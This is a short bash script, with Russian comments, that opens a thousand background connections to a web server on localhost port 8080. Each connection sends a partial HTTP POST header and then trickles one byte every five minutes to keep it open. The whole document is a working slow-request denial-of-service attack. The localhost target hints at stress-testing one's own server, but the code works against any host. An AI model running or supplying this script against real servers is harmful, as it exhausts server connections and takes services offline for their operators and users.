#!/bin/bash

for i in {1..1000}; do
  (
    exec 3>/dev/tcp/localhost/8080
    # Отправляем начало запроса и не закрываем соединение
    echo -en "POST / HTTP/1.1\r\nHost: localhost\r\nContent-Length: 1000000\r\n" >&3
    # Периодически отправляем по байту, чтобы соединение не разорвалось
    while :; do
      sleep 300  # 5 минут между байтами
      echo -n "X" >&3
    done
  ) &
  echo "Соединение $i создано"
  sleep 0.01
done
